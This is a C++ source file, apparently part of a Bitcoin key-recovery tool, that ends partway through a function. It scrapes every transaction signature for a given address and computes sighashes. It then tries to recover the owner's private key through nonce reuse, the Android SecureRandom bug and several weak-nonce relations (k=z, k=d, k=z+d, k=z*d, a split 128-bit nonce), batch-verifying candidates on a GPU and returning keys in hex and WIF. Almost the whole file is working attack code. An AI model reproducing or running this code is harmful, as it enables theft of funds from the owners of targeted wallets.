#include "single_addr_scan.h"
#include "blockchain.h"
#include "tx_parser.h"
#include "sighash.h"
#include "privkey_recovery.h"
#include "brainwallet.h"
#include "input_parser.h"
#include "address_gen.h"
#include "nonce_analysis.h"
#include "lattice_attack.h"

#include <curl/curl.h>
#include <openssl/bn.h>
#include <openssl/evp.h>
#include <openssl/hmac.h>
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <cstdint>
#include <string>
#include <vector>
#include <map>
#include <set>
#include <algorithm>
#include <fstream>
#include <sstream>
#include <functional>
#include <sys/stat.h>
#include <dirent.h>

// ============================================================================
// Minimal 256-bit modular arithmetic over secp256k1 group order n
// Used for check_k_equals_d candidate derivation
// Representation: uint32_t[8] big-endian (word[0] = most significant)
// ============================================================================

static const uint32_t SECP256K1_N[8] = {
    0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFE,
    0xBAAEDCE6, 0xAF48A03B, 0xBFD25E8C, 0xD0364141
};
static const uint32_t SECP256K1_N_MINUS2[8] = {
    0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFE,
    0xBAAEDCE6, 0xAF48A03B, 0xBFD25E8C, 0xD036413F
};

typedef uint32_t u256[8];

static int u256_cmp(const u256 a, const u256 b) {
    for (int i = 0; i < 8; i++) {
        if (a[i] < b[i]) return -1;
        if (a[i] > b[i]) return  1;
    }
    return 0;
}

static void u256_copy(const u256 src, u256 dst) {
    for (int i = 0; i < 8; i++) dst[i] = src[i];
}

static uint32_t u256_add(const u256 a, const u256 b, u256 out) {
    uint64_t carry = 0;
    for (int i = 7; i >= 0; i--) {
        uint64_t s = (uint64_t)a[i] + b[i] + carry;
        out[i] = (uint32_t)s;
        carry  = s >> 32;
    }
    return (uint32_t)carry;
}

static void u256_sub(const u256 a, const u256 b, u256 out) {
    uint32_t borrow = 0;
    for (int i = 7; i >= 0; i--) {
        uint64_t av = a[i];
        uint64_t bv = (uint64_t)b[i] + borrow;
        if (av >= bv) {
            out[i] = (uint32_t)(av - bv);
            borrow = 0;
        } else {
            out[i] = (uint32_t)(av + 0x100000000ULL - bv);
            borrow = 1;
        }
    }
}

static void addmod_n(const u256 a, const u256 b, u256 out) {
    uint32_t carry = u256_add(a, b, out);
    if (carry || u256_cmp(out, SECP256K1_N) >= 0)
        u256_sub(out, SECP256K1_N, out);
}

static void submod_n(const u256 a, const u256 b, u256 out) {
    if (u256_cmp(a, b) >= 0) {
        u256_sub(a, b, out);
    } else {
        u256 tmp;
        u256_sub(b, a, tmp);
        u256_sub(SECP256K1_N, tmp, out);
    }
}

// ============================================================================
// Modular arithmetic mod N — powered by OpenSSL BN (correct and simple)
// ============================================================================

// Helper: u256 (big-endian uint32[8]) → BIGNUM
static BIGNUM* u256_to_bn(const u256 v) {
    uint8_t bytes[32];
    for (int i = 0; i < 8; i++) {
        bytes[i*4+0] = (v[i] >> 24) & 0xFF;
        bytes[i*4+1] = (v[i] >> 16) & 0xFF;
        bytes[i*4+2] = (v[i] >>  8) & 0xFF;
        bytes[i*4+3] = (v[i]      ) & 0xFF;
    }
    return BN_bin2bn(bytes, 32, nullptr);
}
// Helper: BIGNUM → u256
static void bn_to_u256(const BIGNUM* bn, u256 out) {
    uint8_t bytes[32] = {};
    int nb = BN_num_bytes(bn);
    if (nb > 0) BN_bn2bin(bn, bytes + (32 - nb));
    for (int i = 0; i < 8; i++)
        out[i] = ((uint32_t)bytes[i*4+0] << 24) | ((uint32_t)bytes[i*4+1] << 16)
               | ((uint32_t)bytes[i*4+2] <<  8) |  (uint32_t)bytes[i*4+3];
}

static BIGNUM* G_BN_N   = nullptr;
static BN_CTX* G_BN_CTX = nullptr;
static void bn_arith_init() {
    if (!G_BN_N) { G_BN_N = u256_to_bn(SECP256K1_N); G_BN_CTX = BN_CTX_new(); }
}

static void mulmod_n(const u256 a, const u256 b, u256 out) {
    bn_arith_init();
    BIGNUM* ba = u256_to_bn(a);
    BIGNUM* bb = u256_to_bn(b);
    BIGNUM* br = BN_new();
    BN_mod_mul(br, ba, bb, G_BN_N, G_BN_CTX);
    bn_to_u256(br, out);
    BN_free(ba); BN_free(bb); BN_free(br);
}

static void invmod_n(const u256 a, u256 out) {
    bn_arith_init();
    BIGNUM* ba = u256_to_bn(a);
    BIGNUM* br = BN_new();
    BN_mod_inverse(br, ba, G_BN_N, G_BN_CTX);
    bn_to_u256(br, out);
    BN_free(ba); BN_free(br);
}


// Parse 64-char hex string into u256 (big-endian)
static bool parse_hex_u256(const std::string& hex, u256 out) {
    if (hex.size() != 64) return false;
    for (int i = 0; i < 8; i++) {
        uint32_t v = 0;
        for (int j = 0; j < 8; j++) {
            char c = hex[i*8 + j];
            int nibble;
            if      (c >= '0' && c <= '9') nibble = c - '0';
            else if (c >= 'a' && c <= 'f') nibble = c - 'a' + 10;
            else if (c >= 'A' && c <= 'F') nibble = c - 'A' + 10;
            else return false;
            v = (v << 4) | (uint32_t)nibble;
        }
        out[i] = v;
    }
    return true;
}

// Convert u256 to 64-char hex string
static std::string u256_to_hex(const u256 v) {
    static const char* H = "0123456789abcdef";
    std::string s;
    s.reserve(64);
    for (int i = 0; i < 8; i++) {
        for (int j = 7; j >= 0; j--) {
            s += H[(v[i] >> (j*4)) & 0xF];
        }
    }
    return s;
}

// Check if u256 is zero
static bool u256_is_zero(const u256 v) {
    for (int i = 0; i < 8; i++) if (v[i]) return false;
    return true;
}

// Count leading zero bits in a 64-char hex string
static int leading_zero_bits_hex(const std::string& hex) {
    int bits = 0;
    for (char c : hex) {
        int nibble;
        if      (c >= '0' && c <= '9') nibble = c - '0';
        else if (c >= 'a' && c <= 'f') nibble = c - 'a' + 10;
        else if (c >= 'A' && c <= 'F') nibble = c - 'A' + 10;
        else break;
        if      (nibble == 0)  { bits += 4; }
        else if (nibble < 2)   { bits += 3; break; }
        else if (nibble < 4)   { bits += 2; break; }
        else if (nibble < 8)   { bits += 1; break; }
        else                   {            break; }
    }
    return bits;
}

// N/2 for secp256k1: used for LOW_S check
// n/2 = 0x7FFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF5D576E7357A4501DDFE92F46681B20A0
static const u256 SECP256K1_N_DIV2 = {
    0x7FFFFFFF, 0xFFFFFFFF, 0xFFFFFFFF, 0xFFFFFFFF,
    0x5D576E73, 0x57A4501D, 0xDFE92F46, 0x681B20A0
};

// ============================================================================
// Directory helpers
// ============================================================================

static void mkdir_p(const char* path) {
    mkdir(path, 0777);
}

// ============================================================================
// collect_single_address_data
// ============================================================================

bool collect_single_address_data(
    const std::string& address,
    std::vector<SigRow>& out_sigs,
    std::function<void(const std::string&, int, int)> progress_cb)
{
    out_sigs.clear();

    // Create output directories
    mkdir_p("RS3B_SINGLE_ADDRESSES");
    mkdir_p("RS3B_SINGLE_ADDRESSES/OLD_SEARCH");

    // Move old result files to OLD_SEARCH before new scan
    {
        DIR* dir = opendir("RS3B_SINGLE_ADDRESSES");
        if (dir) {
            struct dirent* ent;
            while ((ent = readdir(dir)) != nullptr) {
                if (ent->d_type != DT_REG) continue;
                std::string src = std::string("RS3B_SINGLE_ADDRESSES/") + ent->d_name;
                std::string dst = std::string("RS3B_SINGLE_ADDRESSES/OLD_SEARCH/") + ent->d_name;
                rename(src.c_str(), dst.c_str());
            }
            closedir(dir);
        }
    }

    CURL* curl = curl_easy_init();
    if (!curl) return false;

    // 1) Get list of outgoing TXIDs
    auto outTxs = query_outgoing_txs(address, curl);

    // Deduplicate TXIDs
    std::set<std::string> uniqueTxids;
    for (const auto& otx : outTxs) {
        if (!otx.txid.empty()) uniqueTxids.insert(otx.txid);
    }

    int totalTx = (int)uniqueTxids.size();
    int txIdx = 0;

    // 2) For each TXID: fetch rawtx + extract sigs
    for (const auto& txid : uniqueTxids) {
        txIdx++;
        {
            char msg[256];
            snprintf(msg, sizeof(msg), "Fetch TX [%d/%d] %.20s...", txIdx, totalTx, txid.c_str());
            if (progress_cb) progress_cb(msg, txIdx, totalTx * 2);
        }

        std::string rawtx = query_rawtx_hex(txid, curl);
        if (rawtx.empty()) continue;

        // 3) Parse signatures
        auto sigs = parse_tx_signatures(txid, rawtx);
        for (const auto& sig : sigs) {
            // Filter: keep only sigs whose pubkey matches our address
            ParsedInput pi;
            if (!parse_input(sig.pubkey_hex, pi)) continue;
            AddressSet as = generate_partial_addresses(pi);
            if (as.addr_compressed != address && as.addr_uncompressed != address)
                continue;

            SigRow row;
            row.address      = address;
            row.txid         = sig.txid;
            row.input_idx    = sig.input_idx;
            row.r            = sig.r_hex;
            row.s            = sig.s_hex;
            row.sighash_type = sig.sighash_type;
            row.pubkey       = sig.pubkey_hex;
            row.z            = "";  // computed below

            // 4) Compute Z
            {
                char msg[256];
                snprintf(msg, sizeof(msg), "Compute Z [%d/%d] %.20s...", txIdx, totalTx, txid.c_str());
                if (progress_cb) progress_cb(msg, totalTx + txIdx, totalTx * 2);
            }
            row.z = compute_z_for_input(rawtx, sig.input_idx, sig.sighash_type, curl);

            out_sigs.push_back(std::move(row));
        }
    }

    if (curl) curl_easy_cleanup(curl);

    // 5) Write RS3B_SINGLE_ADDRESSES/<addr>.csv
    std::string csv_path = "RS3B_SINGLE_ADDRESSES/" + address + ".csv";
    FILE* fp = fopen(csv_path.c_str(), "w");
    if (fp) {
        fprintf(fp, "ADDRESS,TXID,INPUT_IDX,R,S,SIGHASH_TYPE,PUBKEY,Z\n");
        for (const auto& row : out_sigs) {
            fprintf(fp, "%s,%s,%d,%s,%s,%02x,%s,%s\n",
                    row.address.c_str(),
                    row.txid.c_str(),
                    row.input_idx,
                    row.r.c_str(),
                    row.s.c_str(),
                    row.sighash_type,
                    row.pubkey.c_str(),
                    row.z.c_str());
        }
        fclose(fp);
    }

    return true;
}

// ============================================================================
// load_single_address_csv
// ============================================================================

bool load_single_address_csv(const std::string& path, std::vector<SigRow>& out_sigs) {
    out_sigs.clear();
    std::ifstream ifs(path);
    if (!ifs.is_open()) return false;

    std::string line;
    bool first = true;
    while (std::getline(ifs, line)) {
        while (!line.empty() && (line.back() == '\r' || line.back() == '\n'))
            line.pop_back();
        if (line.empty()) continue;
        if (first) { first = false; continue; }

        // CSV: ADDRESS,TXID,INPUT_IDX,R,S,SIGHASH_TYPE,PUBKEY,Z
        std::vector<std::string> fields;
        {
            std::stringstream ss(line);
            std::string f;
            while (std::getline(ss, f, ',')) fields.push_back(f);
        }
        if (fields.size() < 7) continue;

        SigRow row;
        row.address      = fields[0];
        row.txid         = fields[1];
        row.input_idx    = std::stoi(fields[2]);
        row.r            = fields[3];
        row.s            = fields[4];
        // SIGHASH_TYPE is hex with no prefix
        row.sighash_type = (uint8_t)std::stoul(fields[5], nullptr, 16);
        row.pubkey       = fields[6];
        row.z            = (fields.size() >= 8) ? fields[7] : "";
        out_sigs.push_back(std::move(row));
    }
    return true;
}

// ============================================================================
// Individual vulnerability checks
// ============================================================================

static VulnResult make_stub(int id, const std::string& key, const std::string& name, bool enabled) {
    VulnResult r;
    r.vuln_id     = id;
    r.vuln_key    = key;
    r.vuln_name   = name;
    r.enabled     = enabled;
    r.implemented = false;
    r.found       = false;
    return r;
}

static VulnResult make_result(int id, const std::string& key, const std::string& name,
                               bool found,
                               const std::string& privkey_hex = "",
                               const std::string& privkey_wif = "",
                               const std::string& pubkey_out  = "",
                               const std::string& note = "") {
    VulnResult r;
    r.vuln_id     = id;
    r.vuln_key    = key;
    r.vuln_name   = name;
    r.enabled     = true;
    r.implemented = true;
    r.found       = found;
    r.privkey_hex = privkey_hex;
    r.privkey_wif = privkey_wif;
    r.pubkey_out  = pubkey_out;
    r.note        = note;
    return r;
}

// 1 - PHANTOM_SIG
static VulnResult check_phantom_sig(const std::vector<SigRow>& sigs) {
    static const std::string ZERO64(64, '0');
    for (const auto& row : sigs) {
        if (row.r == ZERO64 || row.s == ZERO64) {
            std::string note = "PHANTOM_SIG in txid=" + row.txid.substr(0, 16) + "... input=" + std::to_string(row.input_idx);
            return make_result(1, "PHANTOM_SIG", "Phantom/NULL Signature", true, "", "", row.pubkey, note);
        }
    }
    return make_result(1, "PHANTOM_SIG", "Phantom/NULL Signature", false);
}

// 3 - SIGHASH_SINGLE_BUG
static VulnResult check_sighash_single_bug(const std::vector<SigRow>& sigs) {
    // Bitcoin Core < 0.6.0 bug: when SIGHASH_SINGLE with no matching output,
    // the sighash returned uint256(1) = "0100000000000000000000000000000000000000000000000000000000000000"
    static const std::string SIGHASH_ONE = "0100000000000000000000000000000000000000000000000000000000000000";
    for (const auto& row : sigs) {
        if (!row.z.empty() && row.z == SIGHASH_ONE) {
            std::string note = "SIGHASH_SINGLE bug in txid=" + row.txid.substr(0, 16) + "... input=" + std::to_string(row.input_idx);
            return make_result(3, "SIGHASH_SINGLE_BUG", "SIGHASH_SINGLE Bug", true, "", "", row.pubkey, note);
        }
    }
    return make_result(3, "SIGHASH_SINGLE_BUG", "SIGHASH_SINGLE Bug", false);
}

// 4 - LOW_S
static VulnResult check_low_s(const std::vector<SigRow>& sigs) {
    for (const auto& row : sigs) {
        if (row.s.size() != 64) continue;
        u256 s_val;
        if (!parse_hex_u256(row.s, s_val)) continue;
        if (u256_cmp(s_val, SECP256K1_N_DIV2) > 0) {
            std::string note = "LOW_S malleability in txid=" + row.txid.substr(0, 16) + "...";
            return make_result(4, "LOW_S", "Low S / Malleabilita", true, "", "", row.pubkey, note);
        }
    }
    return make_result(4, "LOW_S", "Low S / Malleabilita", false);
}

// 5 - WEAK_R
static VulnResult check_weak_r(const std::vector<SigRow>& sigs) {
    for (const auto& row : sigs) {
        int zbits = leading_zero_bits_hex(row.r);
        if (zbits >= WEAK_R_THRESHOLD_BITS) {
            char note[256];
            snprintf(note, sizeof(note), "WEAK_R: %d leading zero bits in R, txid=%.16s...",
                     zbits, row.txid.c_str());
            return make_result(5, "WEAK_R", "Weak R Detection", true, "", "", row.pubkey, note);
        }
    }
    return make_result(5, "WEAK_R", "Weak R Detection", false);
}

// 6 - NONCE_REUSE
static VulnResult check_nonce_reuse(const std::vector<SigRow>& sigs) {
    // Map R value -> first SigRow index
    std::map<std::string, int> r_map;
    for (int i = 0; i < (int)sigs.size(); i++) {
        const auto& row = sigs[i];
        auto it = r_map.find(row.r);
        if (it != r_map.end()) {
            // Found duplicate R - nonce reuse!
            const auto& row1 = sigs[it->second];
            const auto& row2 = row;
            if (row1.z.empty() || row2.z.empty()) {
                // Can't recover without z
                std::string note = "NONCE_REUSE: R duplicato ma z non disponibile";
                return make_result(6, "NONCE_REUSE", "Nonce Reuse", true, "", "", row.pubkey, note);
            }
            RecoveredKey rk = recover_from_nonce_reuse(
                row1.address, row1.pubkey,
                row1.txid, row1.input_idx,
                row2.txid, row2.input_idx,
                row1.r,
                row1.s, row1.z,
                row2.s, row2.z);
            if (!rk.privkey_hex.empty()) {
                return make_result(6, "NONCE_REUSE", "Nonce Reuse", true,
                                   rk.privkey_hex, rk.privkey_wif, rk.pubkey, rk.note);
            }
            // Recovery failed (degenerate case)
            return make_result(6, "NONCE_REUSE", "Nonce Reuse", true, "", "", row.pubkey,
                               "NONCE_REUSE: R duplicato, recovery fallita");
        }
        r_map[row.r] = i;
    }
    return make_result(6, "NONCE_REUSE", "Nonce Reuse", false);
}

// 7 - ANDROID_SECURERANDOM (same logic as NONCE_REUSE)
static VulnResult check_android_securerandom(const std::vector<SigRow>& sigs) {
    VulnResult r = check_nonce_reuse(sigs);
    r.vuln_id   = 7;
    r.vuln_key  = "ANDROID_SECURERANDOM";
    r.vuln_name = "Android SecureRandom Bug";
    if (!r.note.empty()) {
        std::string pfx = "ANDROID_SECURERANDOM: ";
        size_t pos = r.note.find("NONCE_REUSE");
        if (pos != std::string::npos) r.note.replace(pos, 11, "ANDROID_SECURERANDOM");
    }
    return r;
}

// 9 - RANGE_NONCE_KZ
// Hypothesis: k = z (nonce == sighash).
// From ECDSA: s = k^{-1}*(z + r*d) mod n, substituting k=z:
//   s*z = z + r*d  =>  d = z*(s-1)*r^{-1} mod n
// GPU-accelerated: collects one candidate per sig, batch-verifies on RTX 3080.
static VulnResult check_range_nonce_kz(const std::string& address, const std::vector<SigRow>& sigs) {
    static const u256 ONE = {0,0,0,0,0,0,0,1};
    std::vector<std::string> candidates;

    for (const auto& row : sigs) {
        if (row.z.empty() || row.r.size() != 64 || row.s.size() != 64 || row.z.size() != 64)
            continue;

        u256 z_val, r_val, s_val;
        if (!parse_hex_u256(row.z, z_val)) continue;
        if (!parse_hex_u256(row.r, r_val)) continue;
        if (!parse_hex_u256(row.s, s_val)) continue;

        if (u256_is_zero(z_val) || u256_is_zero(r_val)) continue;

        // s_minus_1 = (s - 1) mod n
        u256 s_minus_1;
        submod_n(s_val, ONE, s_minus_1);
        if (u256_is_zero(s_minus_1)) continue;  // s=1 => d=0

        // zs1 = z * (s-1) mod n
        u256 zs1;
        mulmod_n(z_val, s_minus_1, zs1);
        if (u256_is_zero(zs1)) continue;

        // d = zs1 * r^{-1} mod n
        u256 r_inv, d_cand;
        invmod_n(r_val, r_inv);
        mulmod_n(zs1, r_inv, d_cand);
        if (u256_is_zero(d_cand)) continue;

        candidates.push_back(u256_to_hex(d_cand));
    }

    if (candidates.empty()) return make_result(9, "RANGE_NONCE_KZ", "Range Nonce k=z", false);

    // GPU: batch verify all candidates in parallel
    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        std::string note = "k=z: nonce uguale al sighash, d=z*(s-1)*r^-1 mod n (GPU batch)";
        return make_result(9, "RANGE_NONCE_KZ", "Range Nonce k=z", true,
                           bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return make_result(9, "RANGE_NONCE_KZ", "Range Nonce k=z", false);
}

// 10 - K_EQUALS_D
// Formula: if k=d, then d = z * (s - r)^(-1) mod n
// GPU-accelerated: collects all candidates then batch-checks on RTX 3080.
static VulnResult check_k_equals_d(const std::string& address, const std::vector<SigRow>& sigs) {
    std::vector<std::string> candidates;
    for (const auto& row : sigs) {
        if (row.z.empty() || row.r.size() != 64 || row.s.size() != 64 || row.z.size() != 64)
            continue;

        u256 z_val, r_val, s_val;
        if (!parse_hex_u256(row.z, z_val)) continue;
        if (!parse_hex_u256(row.r, r_val)) continue;
        if (!parse_hex_u256(row.s, s_val)) continue;

        // Compute s - r mod n
        u256 s_minus_r;
        submod_n(s_val, r_val, s_minus_r);
        if (u256_is_zero(s_minus_r)) continue;

        // Compute (s - r)^(-1) mod n
        u256 inv_smr;
        invmod_n(s_minus_r, inv_smr);

        // d_candidate = z * (s - r)^(-1) mod n
        u256 d_cand;
        mulmod_n(z_val, inv_smr, d_cand);
        if (u256_is_zero(d_cand)) continue;

        std::string d_hex = u256_to_hex(d_cand);
        candidates.push_back(d_hex);
    }
    if (candidates.empty()) return make_result(10, "K_EQUALS_D", "k=d (nonce=privkey)", false);

    // GPU: batch verify all candidates in parallel
    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        std::string note = "k=d: nonce uguale alla chiave privata (GPU batch)";
        return make_result(10, "K_EQUALS_D", "k=d (nonce=privkey)", true,
                           bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return make_result(10, "K_EQUALS_D", "k=d (nonce=privkey)", false);
}

// DEAD CODE PATH — replaced by GPU batch above; kept for reference only
[[maybe_unused]] static VulnResult check_k_equals_d_cpu_ref(const std::string& address, const std::vector<SigRow>& sigs) {
    for (const auto& row : sigs) {
        if (row.z.empty() || row.r.size() != 64 || row.s.size() != 64 || row.z.size() != 64)
            continue;
        u256 z_val, r_val, s_val;
        if (!parse_hex_u256(row.z, z_val)) continue;
        if (!parse_hex_u256(row.r, r_val)) continue;
        if (!parse_hex_u256(row.s, s_val)) continue;
        u256 s_minus_r; submod_n(s_val, r_val, s_minus_r);
        if (u256_is_zero(s_minus_r)) continue;
        u256 inv_smr; invmod_n(s_minus_r, inv_smr);
        u256 d_cand; mulmod_n(z_val, inv_smr, d_cand);
        if (u256_is_zero(d_cand)) continue;
        std::string d_hex = u256_to_hex(d_cand);

        // Verify: d_candidate * G == pubkey (via address derivation)
        BrainwalletResult bwr = brainwallet_from_privkey_hex(address, d_hex);
        if (!bwr.privkey_hex.empty()) {
            std::string note = "k=d: nonce uguale alla chiave privata, txid=" +
                               row.txid.substr(0, 16) + "...";
            return make_result(10, "K_EQUALS_D", "k=d (nonce=privkey)", true,
                               bwr.privkey_hex, bwr.privkey_wif,
                               bwr.pubkey_compressed, note);
        }
    }
    return make_result(10, "K_EQUALS_D", "k=d (nonce=privkey)", false);
}

// 11 - RANGE_NONCE_KZP
// Hypothesis: k_i = (Z_i >> 128) * 2^128 + (d >> 128)
// Substituting into s_i*k_i = Z_i + R_i*d (mod n) for two sigs gives a 2x2 system:
//   A_i = (s_i - R_i*2^128) mod n
//   C_i = (Z_i - s_i*(Z_i>>128)*2^128) mod n
//   A_1*X - R_1*L = C_1  ,  A_2*X - R_2*L = C_2
// Solved by Cramer's rule; valid only if X < 2^128 and L < 2^128.
// d = X*2^128 + L.
// GPU-accelerated: collects algebraic candidates, batch-verifies on RTX 3080.
static VulnResult check_range_nonce_kzp(const std::string& address, const std::vector<SigRow>& sigs) {
    std::vector<const SigRow*> valid;
    for (const auto& row : sigs) {
        if (!row.z.empty() && row.z.size() == 64 && row.r.size() == 64 && row.s.size() == 64)
            valid.push_back(&row);
    }
    if (valid.size() < 2) return make_result(11, "RANGE_NONCE_KZP", "Range Nonce k=Zh128||dh128", false);

    static const u256 TWO128 = {0,0,0,1,0,0,0,0};
    std::vector<std::string> candidates;

    for (size_t i = 0; i < valid.size(); i++) {
        for (size_t j = i + 1; j < valid.size(); j++) {
            const SigRow& sig1 = *valid[i];
            const SigRow& sig2 = *valid[j];

            u256 r1, s1, z1, r2, s2, z2;
            if (!parse_hex_u256(sig1.r, r1) || !parse_hex_u256(sig1.s, s1) || !parse_hex_u256(sig1.z, z1))
                continue;
            if (!parse_hex_u256(sig2.r, r2) || !parse_hex_u256(sig2.s, s2) || !parse_hex_u256(sig2.z, z2))
                continue;

            // Zh128_i = upper 128 bits of z_i (lower 128 bits zeroed)
            u256 Zh1 = {z1[0],z1[1],z1[2],z1[3],0,0,0,0};
            u256 Zh2 = {z2[0],z2[1],z2[2],z2[3],0,0,0,0};

            // A_i = (s_i - R_i*2^128) mod n
            u256 R128_1, R128_2, A1, A2;
            mulmod_n(r1, TWO128, R128_1);
            mulmod_n(r2, TWO128, R128_2);
            submod_n(s1, R128_1, A1);
            submod_n(s2, R128_2, A2);

            // C_i = (z_i - s_i*Zh128_i) mod n
            u256 sZh1, sZh2, C1, C2;
            mulmod_n(s1, Zh1, sZh1);
            mulmod_n(s2, Zh2, sZh2);
            submod_n(z1, sZh1, C1);
            submod_n(z2, sZh2, C2);

            // det = R1*A2 - R2*A1 mod n
            u256 R1A2, R2A1, det;
            mulmod_n(r1, A2, R1A2);
            mulmod_n(r2, A1, R2A1);
            submod_n(R1A2, R2A1, det);
            if (u256_is_zero(det)) continue;

            // X = (R1*C2 - R2*C1) * det^{-1} mod n
            u256 R1C2, R2C1, numX, det_inv, X;
            mulmod_n(r1, C2, R1C2);
            mulmod_n(r2, C1, R2C1);
            submod_n(R1C2, R2C1, numX);
            invmod_n(det, det_inv);
            mulmod_n(numX, det_inv, X);

            // X must fit in 128 bits
            if (X[0] || X[1] || X[2] || X[3]) continue;

            // L = (A1*X - C1) * R1^{-1} mod n
            u256 A1X, A1X_C1, R1_inv, L;
            mulmod_n(A1, X, A1X);
            submod_n(A1X, C1, A1X_C1);
            invmod_n(r1, R1_inv);
            mulmod_n(A1X_C1, R1_inv, L);

            // L must fit in 128 bits
            if (L[0] || L[1] || L[2] || L[3]) continue;

            // d = X*2^128 + L → {X[4..7], L[4..7]}
            u256 d_cand = {X[4],X[5],X[6],X[7],L[4],L[5],L[6],L[7]};
            if (u256_is_zero(d_cand) || u256_cmp(d_cand, SECP256K1_N) >= 0) continue;

            candidates.push_back(u256_to_hex(d_cand));
        }
    }

    if (candidates.empty()) return make_result(11, "RANGE_NONCE_KZP", "Range Nonce k=Zh128||dh128", false);

    // GPU: batch verify all candidates in parallel
    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        std::string note = "k=Zh128||dh128: sistema 2x2 Cramer, d=X*2^128+L (GPU batch)";
        return make_result(11, "RANGE_NONCE_KZP", "Range Nonce k=Zh128||dh128", true,
                           bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return make_result(11, "RANGE_NONCE_KZP", "Range Nonce k=Zh128||dh128", false);
}

// 2 - DESERIALIZE_SIG
// Detects signatures with anomalies in DER encoding / value constraints:
//   a) Non-standard R or S length (parsed field != 64 hex chars)
//   b) R >= N or S >= N — out-of-range scalar (pre-BIP66 nodes accepted these)
//   c) Invalid sighash_type byte — not in {0x01,0x02,0x03,0x81,0x82,0x83}
// Values == 0 are caught by PHANTOM_SIG (#1); this catches the other anomalies.
static VulnResult check_deserialize_sig(const std::vector<SigRow>& sigs) {
    for (const auto& row : sigs) {
        // (a) Non-standard length: our parser always produces 64-char hex, so
        //     this fires only if a SigRow was created via an unusual code path.
        if (row.r.size() != 64 || row.s.size() != 64) {
            char note[256];
            snprintf(note, sizeof(note),
                     "DESERIALIZE_SIG: R/S length %zu/%zu (expected 64), txid=%.16s... input=%d",
                     row.r.size(), row.s.size(), row.txid.c_str(), row.input_idx);
            return make_result(2, "DESERIALIZE_SIG", "DeserializeSignature",
                               true, "", "", row.pubkey, note);
        }

        u256 r_val, s_val;
        if (!parse_hex_u256(row.r, r_val) || !parse_hex_u256(row.s, s_val)) continue;

        // (b) R >= N or S >= N — mathematically invalid ECDSA scalar
        if (u256_cmp(r_val, SECP256K1_N) >= 0) {
            std::string note = "DESERIALIZE_SIG: R>=n (out-of-range), txid="
                               + row.txid.substr(0, 16) + "...";
            return make_result(2, "DESERIALIZE_SIG", "DeserializeSignature",
                               true, "", "", row.pubkey, note);
        }
        if (u256_cmp(s_val, SECP256K1_N) >= 0) {
            std::string note = "DESERIALIZE_SIG: S>=n (out-of-range), txid="
                               + row.txid.substr(0, 16) + "...";
            return make_result(2, "DESERIALIZE_SIG", "DeserializeSignature",
                               true, "", "", row.pubkey, note);
        }

        // (c) Invalid sighash_type: valid set is ALL/NONE/SINGLE ± ANYONECANPAY
        uint8_t st = row.sighash_type;
        bool valid_sht = (st == 0x01 || st == 0x02 || st == 0x03 ||
                          st == 0x81 || st == 0x82 || st == 0x83);
        if (!valid_sht) {
            char note[256];
            snprintf(note, sizeof(note),
                     "DESERIALIZE_SIG: sighash_type=0x%02x invalido, txid=%.16s...",
                     st, row.txid.c_str());
            return make_result(2, "DESERIALIZE_SIG", "DeserializeSignature",
                               true, "", "", row.pubkey, note);
        }
    }
    return make_result(2, "DESERIALIZE_SIG", "DeserializeSignature", false);
}

// 13 - K_PLUS_D  (GPU-accelerated)
// If k = z + d mod n:  d = z*(1-s)*(s-r)^{-1} mod n
// CPU computes one candidate per sig (fast), GPU verifies all in parallel.
static VulnResult check_k_plus_d(const std::string& address, const std::vector<SigRow>& sigs) {
    static u256 ONE = {0,0,0,0,0,0,0,1};
    std::vector<std::string> candidates;
    for (const auto& row : sigs) {
        if (row.z.empty() || row.r.size() != 64 || row.s.size() != 64 || row.z.size() != 64)
            continue;
        u256 z_val, r_val, s_val;
        if (!parse_hex_u256(row.z, z_val)) continue;
        if (!parse_hex_u256(row.r, r_val)) continue;
        if (!parse_hex_u256(row.s, s_val)) continue;

        u256 s_minus_r;
        submod_n(s_val, r_val, s_minus_r);
        if (u256_is_zero(s_minus_r)) continue;

        u256 one_minus_s;
        submod_n(ONE, s_val, one_minus_s);
        if (u256_is_zero(one_minus_s)) continue;

        u256 inv_smr, z_oms, d_cand;
        invmod_n(s_minus_r, inv_smr);
        mulmod_n(z_val, one_minus_s, z_oms);
        mulmod_n(z_oms, inv_smr, d_cand);
        if (u256_is_zero(d_cand)) continue;

        candidates.push_back(u256_to_hex(d_cand));
    }
    if (candidates.empty()) return make_result(13, "K_PLUS_D", "k=z+d mod n", false);

    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
        return make_result(13, "K_PLUS_D", "k=z+d mod n", true,
                           bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed,
                           "k=z+d: nonce=sighash+privkey (GPU batch)");
    }
    return make_result(13, "K_PLUS_D", "k=z+d mod n", false);
}

// 14 - K_MUL_D  (GPU-accelerated)
// If k = z * d mod n:  d = z*(s*z - r)^{-1} mod n
static VulnResult check_k_mul_d(const std::string& address, const std::vector<SigRow>& sigs) {
    std::vector<std::string> candidates;
    for (const auto& row : sigs) {
        if (row.z.empty() || row.r.size() != 64 || row.s.size() != 64 || row.z.size() != 64)
            continue;
        u256 z_val, r_val, s_val;
        if (!parse_hex_u256(row.z, z_val)) continue;
        if (!parse_hex_u256(row.r, r_val)) continue;
        if (!parse_hex_u256(row.s, s_val)) continue;

        u256 sz;
        mulmod_n(s_val, z_val, sz);

        u256 sz_minus_r;
        submod_n(sz, r_val, sz_minus_r);
        if (u256_is_zero(sz_minus_r)) continue;

        u256 inv_szr, d_cand;
        invmod_n(sz_minus_r, inv_szr);
        mulmod_n(z_val, inv_szr, d_cand);
        if (u256_is_zero(d_cand)) continue;

        candidates.push_back(u256_to_hex(d_cand));
    }
    if (candidates.empty()) return make_result(14, "K_MUL_D", "k=z*d mod n", false);

    BrainwalletResult bwr = cuda_batch_check_candidates(address, candidates);
    if (!bwr.privkey_hex.empty()) {
